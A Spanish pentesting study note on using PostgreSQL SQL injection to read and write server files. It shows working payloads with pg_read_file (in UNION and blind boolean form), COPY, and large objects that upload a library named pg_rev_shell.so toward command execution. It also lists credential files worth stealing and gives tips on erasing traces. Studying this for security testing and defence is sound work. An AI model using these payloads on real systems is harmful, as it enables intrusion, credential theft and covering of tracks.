---
tags:
  - Web/Red-Team
  - SQLi
  - Pentesting/Explotacion
Descripción: "Las tres vías de PostgreSQL y la que de verdad importa en blind: pg_read_file dentro de un SELECT frente a COPY, que exige stacked queries"
Fecha de actualización: 2026-12-14
Nota previa: "[[07 - SQL Injection de segundo orden]]"
Nota siguiente: "[[09 - PostgreSQL ejecución de comandos]]"
Area: "[[SQLi Avanzado.base|SQLi Avanzado]]"
---

Con privilegios suficientes, una SQLi en PostgreSQL permite leer y escribir ficheros del servidor —el equivalente al [[07 - Lectura de archivos|`LOAD_FILE`/`INTO OUTFILE` de MySQL]] y al [[12 - MSSQL lectura de archivos|`OPENROWSET` de MSSQL]]—. <mark style="background: #FFB8EBA6;">Las operaciones corren como el usuario del SO `postgres`</mark>, así que sus permisos limitan el alcance.

Hay tres vías, y **la elección no la decide la comodidad sino el canal de inyección que tengas**.

# La distinción que lo decide todo

| Vía | Forma SQL | ¿Sirve en UNION / boolean blind? |
| - | - | - |
| `pg_read_file()` | Una **función** en un `SELECT` | <mark style="background: #FF5582A6;">**Sí**</mark> |
| `COPY ... FROM` | Una **sentencia** completa | No: exige stacked queries |
| Large objects | Varias sentencias | No: exige stacked queries |

Esto es lo que casi ninguna fuente dice y lo que determina si puedes leer un fichero o no. <mark style="background: #8000E1A6;">`COPY` y los large objects son sentencias, así que necesitan que la aplicación permita apilar consultas con `;`</mark> — algo que el driver JDBC de PostgreSQL sí tolera, pero que un `PreparedStatement` mal usado o un parámetro dentro de un `WHERE` no siempre permite. `pg_read_file()` es una función: cabe en una subconsulta, en un `UNION SELECT` y dentro de una condición booleana.

En una SQLi a ciegas en un `WHERE`, la única vía viable de las tres es la primera.

# Vía 1: funciones de acceso a ficheros

```sql
SELECT pg_read_file('/etc/passwd');                       -- texto completo
SELECT pg_read_file('postgresql.conf', 0, 10000);         -- offset y longitud
SELECT encode(pg_read_binary_file('/etc/shadow'), 'hex'); -- binario a hex
SELECT pg_ls_dir('/var/lib/postgresql/13/main');          -- listar directorio
SELECT (pg_stat_file('/etc/passwd')).size;                -- metadatos: tamaño, mtime
```

En una inyección a ciegas, la misma función dentro del oráculo:

```sql
' AND ascii(substring(pg_read_file('/etc/passwd'),1,1)) > 100 -- -
' UNION SELECT NULL, pg_read_file('/var/www/html/config.php'), NULL -- -
```

**Privilegios.** La documentación es explícita:

> *"This function is restricted to superusers by default, but other users can be granted EXECUTE to run the function."*

Y sobre el alcance:

> *"Only files within the database cluster directory and the `log_directory` can be accessed, unless the user is a superuser or is granted the role `pg_read_server_files`."*

> [!important]+
> La advertencia que acompaña a ese permiso en la propia documentación explica por qué es tan jugoso: *"granting users the EXECUTE privilege on `pg_read_file()`, or related functions, allows them the ability to read any file on the server that the database server process can read; **these functions bypass all in-database privilege checks**"*.
>
> <mark style="background: #FFB86CA6;">Es decir: si alguien concedió EXECUTE sobre `pg_read_file` a la cuenta de la aplicación, no hay nada más que comprobar</mark>. No importan los permisos sobre tablas ni el *row level security*: tienes lectura arbitraria del sistema de ficheros con los permisos de `postgres`.
>
> Cuando no eres superusuario ni tienes `pg_read_server_files`, sigues pudiendo leer dentro del directorio del cluster con rutas relativas — y ahí están `postgresql.conf`, `pg_hba.conf` y los ficheros de las propias tablas.

Comprobación de privilegios, barata en blind:

```sql
SELECT current_setting('is_superuser');                        -- 'on' / 'off'
SELECT pg_has_role(current_user,'pg_read_server_files','member');
SELECT has_function_privilege(current_user,'pg_read_file(text)','execute');
```

# Vía 2: `COPY`

Pensado para importar y exportar tablas. Para **leer**:

```sql
CREATE TABLE tmp (t TEXT);
COPY tmp FROM '/etc/passwd';
SELECT * FROM tmp;
DROP TABLE tmp;
```

> [!warning]+
> `COPY` espera columnas separadas (delimitador `\t` por defecto), así que un fichero con tabulaciones (`/etc/hosts`) falla con `extra data after last expected column`. <mark style="background: #FFB86CA6;">La solución es un delimitador improbable</mark>: `COPY tmp FROM '/etc/hosts' DELIMITER E'\x07';`. Si el fichero contiene comillas o barras invertidas, añade `WITH (FORMAT text, QUOTE E'\x01')` o usa `pg_read_file` y olvídate del parseo.

Para **escribir**:

```sql
CREATE TABLE tmp (t TEXT);
INSERT INTO tmp VALUES ('contenido a escribir');
COPY tmp TO '/tmp/proof.txt';
DROP TABLE tmp;
```

Privilegios: superusuario, o los roles `pg_read_server_files` / `pg_write_server_files`.

# Vía 3: large objects

Más complejo, pero es **la única que maneja binarios sin corromperlos**. Para leer:

```sql
SELECT lo_import('/etc/passwd');          -- devuelve un OID, p.ej. 16513
SELECT encode(lo_get(16513), 'hex');      -- bytea a hexstring (se decodifica con: xxd -r -p)
```

Para **escribir** —el caso que habilita el RCE—, se crea un large object con OID conocido, se insertan los datos hex en `pg_largeobject` en páginas de **máximo 2 kB** (`LOBLKSIZE` = `BLCKSZ/4`) —un binario grande necesita varios `INSERT` con `pageno` incremental— y se exporta:

```sql
SELECT lo_create(31337);
INSERT INTO pg_largeobject (loid, pageno, data) VALUES (31337, 0, DECODE('7f454c46...','HEX'));
INSERT INTO pg_largeobject (loid, pageno, data) VALUES (31337, 1, DECODE('...','HEX'));
SELECT lo_export(31337, '/tmp/pg_rev_shell.so');
SELECT lo_unlink(31337);
```

<mark style="background: #ADCCFFA6;">Esta es la vía para subir una librería compartida (`.so`)</mark> y cargarla como [[09 - PostgreSQL ejecución de comandos|extensión maliciosa]]. Si los `INSERT` directos fallan por permisos, `lo_put` es la alternativa. `lo_import`/`lo_export` requieren **superusuario**: no hay rol granular equivalente.

# Qué leer, por orden de valor

| Fichero | Qué da |
| - | - |
| `postgresql.conf` (relativo) | Configuración, rutas, extensiones cargadas |
| `pg_hba.conf` (relativo) | <mark style="background: #FF5582A6;">Reglas de autenticación: revela si hay `trust` local</mark> |
| `/var/www/html/config.php`, `application.properties` | Credenciales de la app, claves |
| `~postgres/.psql_history` | Consultas ejecutadas a mano, a veces con contraseñas |
| `~postgres/.ssh/id_rsa`, `/home/*/.ssh/authorized_keys` | Movimiento lateral |
| `/proc/self/environ` | Variables de entorno del proceso postgres |
| El propio JAR o fuente de la app | Convierte el ataque en [[01 - Decompilación de archivos Java\|caja blanca]] |

`pg_hba.conf` merece un comentario: si contiene una línea `local all postgres trust`, y has conseguido RCE aunque sea limitada, te conectas como superusuario sin contraseña.

> [!warning]+
> **OPSEC.** Usa tablas temporales y borra los rastros (`DROP TABLE`, `lo_unlink`): los large objects residuales quedan en `pg_largeobject` y delatan el ataque con el contenido íntegro de lo que subiste. <mark style="background: #FF5582A6;">Y la lectura de ficheros deja huella propia</mark>: con `log_statement = 'all'` o pgaudit activos, cada `pg_read_file('/etc/shadow')` queda registrado textualmente ([[04 - Búsqueda de errores SQL en los logs|logs del motor]]). No hay forma de leer un fichero sin dejar la sentencia escrita en algún sitio.

> [!info]+
> **Comparativa por motor** (todas requieren privilegios elevados, cada vez más restringidos):
> | Motor | Leer | Escribir |
> | - | - | - |
> | PostgreSQL | `pg_read_file()`, `COPY FROM`, `lo_import` | `COPY TO`, `lo_export` |
> | MySQL | `LOAD_FILE()` | `INTO OUTFILE`, `INTO DUMPFILE` |
> | MSSQL | `OPENROWSET(BULK...)` | Vía `xp_cmdshell` / OLE Automation |
>
> En MySQL, además, `secure_file_priv` limita los directorios y por defecto está activo desde 5.7.6; en MSSQL, `OPENROWSET` requiere `ADMINISTER BULK OPERATIONS`.

La escritura de ficheros no es un fin: combinada con las extensiones, lleva a la ejecución de comandos ([[09 - PostgreSQL ejecución de comandos]]).

> [!info]+ Fuentes
> - Citas textuales sobre privilegios, concesión de EXECUTE y el aviso de que estas funciones *"bypass all in-database privilege checks"*: [PostgreSQL — *Generic File Access Functions*](https://www.postgresql.org/docs/current/functions-admin.html) (sección 9.29.9 de la documentación *current*).
> - [PostgreSQL — `COPY`](https://www.postgresql.org/docs/current/sql-copy.html) (delimitadores y formatos) · [Large Objects](https://www.postgresql.org/docs/current/largeobjects.html) (`lo_import`/`lo_export`/`lo_put`) · [`pg_largeobject`](https://www.postgresql.org/docs/current/catalog-pg-largeobject.html) (`LOBLKSIZE` = `BLCKSZ/4` = 2 kB por defecto) · [Predefined Roles](https://www.postgresql.org/docs/current/predefined-roles.html) (`pg_read_server_files`, `pg_write_server_files`).
> - [MySQL — `secure_file_priv`](https://dev.mysql.com/doc/refman/8.4/en/server-system-variables.html#sysvar_secure_file_priv).
> - Consultado 2026-12-14.
